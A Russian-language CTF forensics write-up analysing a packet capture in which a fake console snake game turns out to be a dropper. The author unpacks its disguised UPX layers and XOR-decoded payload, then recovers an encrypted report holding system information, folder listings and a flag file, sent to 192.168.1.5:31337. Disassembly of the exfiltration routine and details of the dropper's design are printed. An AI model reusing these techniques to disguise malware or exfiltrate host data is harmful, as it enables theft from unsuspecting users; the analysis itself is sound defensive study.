# Доверяй но проверяй

Duckerz · FORENSICS

> Неизвестный источник, подозрительный файл и ни о чём не подозревающая жертва... Теперь вам кажется что кто-то незнакомый узнал нечто большее о вашем компьютере. Выясните, какие данные подверглись утечке.

## `./recon`

На руках `trust_but_verify.pcapng`. Открыл в Wireshark, отфильтровал по `http.request`. Всего три запроса.

```text
621    GET /index.html
689    GET /favicon.ico
1008   GET /game.exe
```

Открыл первый запрос через Follow TCP Stream. Там страничка с заголовком "Snake Game: CMD Edition" и кнопкой скачать `game.exe`. Змейка в консоли, почему бы и нет.

В `tcp.stream == 4` хост `192.168.1.7` забрал с `192.168.1.5:8080` 61 952 байта. Причём `200 OK` уже видно в 1013-м кадре, а в нём одни заголовки. Последний кусок файла пришёл раньше предпоследнего, Wireshark собрал ответ целиком на кадре 1029.

Через `File → Export Objects → HTTP` сохранил `game.exe` как `game.bin`. Дальше всё в статике.

## `./upx`

```sh
file game.bin
objdump -h game.bin
objdump -p game.bin
xxd -g 1 -s 0x200 -l 16 game.bin
```

```text
PE32+ executable (console) x86-64

Idx Name     Size       VMA                Type
  0 DAT0     00000000   0000000140001000   BSS
  1 DAT1     0000ee00   0000000140015000   DATA
  2 DAT2     00000200   0000000140024000   DATA

00000200: 35 2e 31 30 00 44 41 54 21 0d 24 02 08 ee ed 8e  5.10.DAT!.$.....
```

Пять импортов на весь бинарь. `LoadLibraryA`, `GetProcAddress`, `VirtualProtect` и два выхода из программы. А чем она вообще рисует змейку и читает клавиатуру?

У `DAT0` на диске 0 байт, в `DAT1` лежит почти весь файл. В самом начале `5.10` и `DAT!`. Очень напоминает `UPX0`, `UPX1`, `UPX2` и `UPX!`. Проверил, что осталось от заголовка.

```python
from pathlib import Path
import struct
import zlib

game = Path("game.bin").read_bytes()
h = game.index(b"DAT!")
method = game[h + 6]
raw_sum, packed_sum, size, packed_size = struct.unpack_from("<4I", game, h + 8)
packed = game[h + 32 : h + 32 + packed_size]

print(hex(h), method, packed_size, size)
print(hex(zlib.adler32(packed)), zlib.adler32(packed) == packed_sum)
```

```text
0x205 2 59981 136798
0xb0a0aedc True
```

Метод `2` — `NRV2B_LE32`. Сжатый блок начинается с `0x225`, Adler-32 сошлась. Сигнатуру поменяли, а всё нужное для распаковки оставили.

Самописным скриптом распаковал `exe` файл

```sh
python3 layers.py outer
```

Получил `outer.raw` на 136 798 байт и дизасм в `outer.asm`. Перед дизассемблированием скрипт восстанавливает относительные адреса переходов после фильтра UPX.

## `./dropper`

```sh
strings -a -n 4 outer.raw | grep -Ei 'diagnos|temp|start %s|ase\.exe|snake'
```

Вот тут я сначала сам себе усложнил жизнь. Искал строки от пяти символов и благополучно пропустил `TEMP`.

```text
\DiagnosH
\DiagnosH
ase.exe
TEMP
start %s
Welcome to the Snake game
1. Use arrow keys to move the snake.
```

Что за `ase.exe`? Нашёл `start %s` по смещению `0x1662c`. В `outer.asm` ссылка на эту строку (`0x1762c`) попалась на `0x1bc1`. Поднялся чуть выше, а там путь собирается кусками прямо в коде.

```text
[rax + 0x00]    \Diagnos
[rax + 0x08]    tics\CHK
[rax + 0x0e]    HKR-Rele
[rax + 0x16]    ase.exe\0
```

Если просто склеить, получится лишнее `HK`. Третья запись идёт со смещения 14, последние два байта предыдущей строки перезаписываются. В итоге змейка зачем-то пишет и запускает **`%TEMP%\Diagnostics\CHKR-Release.exe`**.

А откуда взялся второй exe? В `fwrite` уходит `0x5600` байт. Пошёл по буферу назад и нашёл цикл.

```asm
1a02: lea   rdx, [rip + 0x10617]   ; RVA 0x12020
1a09: movzx r8d, byte ptr [rax + rdx]
...
1a1e: and   edx, 0x7
...
1a27: lea   rdx, [rip + 0x105da]   ; RVA 0x12008
1a2e: movzx ecx, byte ptr [rax + rdx]
...
1a48: xor   edx, ecx
1a4a: mov   byte ptr [rax], dl
...
1a59: mov   edx, 0x5600
1a5e: cmp   eax, edx
1a60: jb    0x19fa
```

`i & 7` даёт индексы от 0 до 7 по кругу. Получается обычный XOR с восьмибайтовой маской. В нашем `outer.raw` нулевое смещение соответствует RVA `0x1000`, поэтому от обоих адресов отнял `0x1000`.

```python
from pathlib import Path

raw = Path("outer.raw").read_bytes()
mask = raw[0x11008:0x11010]
data = raw[0x11020:0x11020 + 0x5600]
inner = bytes(b ^ mask[i % 8] for i, b in enumerate(data))

print(inner[:2], len(inner), inner[0x200:0x209])
```

```text
b'MZ' 22016 b'5.10\x00DAT!'
```

Опять `DAT!`. Распаковал второй раз тем же скриптом. В аргументах RVA массива, его размер, RVA маски и её длина.

```sh
python3 layers.py inner 0x12020 0x5600 0x12008 8
```

На втором слое у меня сначала не сходилась Adler-32. Посчитал `start2` и `end2`, а срез сделал по старым `start:end`. Python молча отдал всё до конца файла, захватил лишние 1 233 байта. Исправил срез, получил 20 234 байта сжатых данных и 71 378 после распаковки.

## `./CHKR-Release.exe`

```sh
strings -a -n 4 inner.raw | grep -Ei 'systeminfo|192\.168|flag\.txt|program files|^===|^(CryptEncrypt|send|connect)$'
```

```text
192.168.1.5
systeminfo
C:\Program Files
C:\Program Files (x86)
C:\flag.txt
=== SYSTEM INFO ===
=== PROGRAM FILES ===
=== PROGRAM FILES (X86) ===
=== EXTRA ===
CryptEncrypt
connect
send
```

А вот и знакомый IP, с него же скачали игру. И даже `C:\flag.txt` есть. Только в бинаре лежит путь к файлу. За самим флагом придётся вернуться в дамп.

Посмотрел, где используются эти строки. `systeminfo` запускается через `CreateProcessA`. Обе папки уходят в одну и ту же функцию с `FindFirstFileA` и `FindNextFileA`, а `C:\flag.txt` читается отдельно. Чуть дальше нашёл строку формата целиком.

```python
from pathlib import Path

raw2 = Path("inner.raw").read_bytes()
pos = raw2.index(b"=== SYSTEM INFO ===")
print(raw2[pos:].split(b"\0", 1)[0].decode("ascii"))
```

```text
=== SYSTEM INFO ===
%s
=== PROGRAM FILES ===
%s
=== PROGRAM FILES (X86) ===
%s
=== EXTRA ===
%s
```

А вот и пропавшие `%s`. По два символа, опять не попали в `strings`. На место последнего подставляется содержимое `C:\flag.txt`. Осталось найти, куда всё это улетело.

## `./tcp`

В Wireshark оставил подключения с машины жертвы на тот же IP.

```text
ip.src == 192.168.1.7 && ip.dst == 192.168.1.5 && tcp.flags.syn == 1 && tcp.flags.ack == 0
```

Три раза на `8080`, а через 12 секунд после скачивания ещё раз, уже на **31337**. Перевёл порт в hex и поискал в `inner.asm`.

```sh
printf '0x%x\n' 31337
grep -i -A6 '0x7a69' inner.asm
```

```asm
1a51: mov  ecx, 0x7a69
1a5d: call qword ptr [rip + 0xcaed]    ; htons
1a63: lea  rcx, [rip + 0x861c]         ; "192.168.1.5"
1a6f: call qword ptr [rip + 0xcae3]    ; inet_addr
```

Совпали и IP, и порт. В этой же функции вызывается `send`. Пошёл в обратную сторону, нашёл вызов `0x1A01` и посмотрел, что ему передают.

```asm
1bbd: lea  r8, [rsp + 0x4c]
1bc2: mov  rcx, rsi
1bc5: mov  edx, eax
1bc7: call 0x1852
1bcf: mov  rbx, rax
...
1be1: mov  edx, dword ptr [rsp + 0x4c]
1be5: mov  rcx, rbx
1be8: call 0x1a01
```

Один и тот же `[rsp + 0x4c]`. Сначала через `lea` передаётся адрес переменной, потом через `mov` из неё читается размер. В `RBX` лежит адрес буфера, который вернула функция `0x1852`. Внутри неё два вызова `CryptEncrypt`, на `0x195a` и `0x19b8`. Первый считает, сколько выделить памяти, второй уже шифрует отчёт.

Открыл `tcp.stream == 27` → Follow TCP Stream → Raw, выбрал направление от `192.168.1.7:58072` к `192.168.1.5:31337` и сохранил как `flow.bin`.

```text
Frame    Seq     Len
4312       1    1448
4313    1449    1448
4314    2897    1448
4315    4345    1448
4316    5793    1088
```

`1448 × 4 + 1088 = 6880` байт. В кадре 4321 сервер подтвердил их все, `ACK = 6881`.

## `./flag`

Расшифровал весь `flow.bin` через OpenSSL, AES-256-CBC. После снятия пяти байт дополнения осталось 6875 байт. Заголовки читаются, а вместо русского текста какая-то каша. Вспомнил, что внутри вывод консольной утилиты Windows. Сохранил вывод OpenSSL в `report.cp866` и прочитал его в `cp866`.

```python
from pathlib import Path

report = Path("report.cp866").read_bytes().decode("cp866")
for part in report.split("=== ")[1:]:
    title, _, body = part.partition(" ===")
    if "PROGRAM FILES" in title:
        print(title, body.count("[DIR]"), body.count("[FILE]"))
    if title == "EXTRA":
        print(body.strip())
```

В выводе `systeminfo` нашёл тот же `192.168.1.7`. Утекли имя хоста `OLEGE_DESKTOP`, владелец `Oleg`, сборка Windows 11 Pro 26200, данные о железе, обновлениях и сетевых адаптерах. Из `Program Files` ушли имена 52 папок и `desktop.ini`, из `Program Files (x86)` ещё 28 папок и `desktop.ini`. Содержимого этих каталогов в отчёте нет.

А вот содержимое `C:\flag.txt` улетело в `EXTRA`. Забрал флаг.

```text
DUCKERZ{v3ry_5u5p1c10u5_5n4k3_g4m3}
```
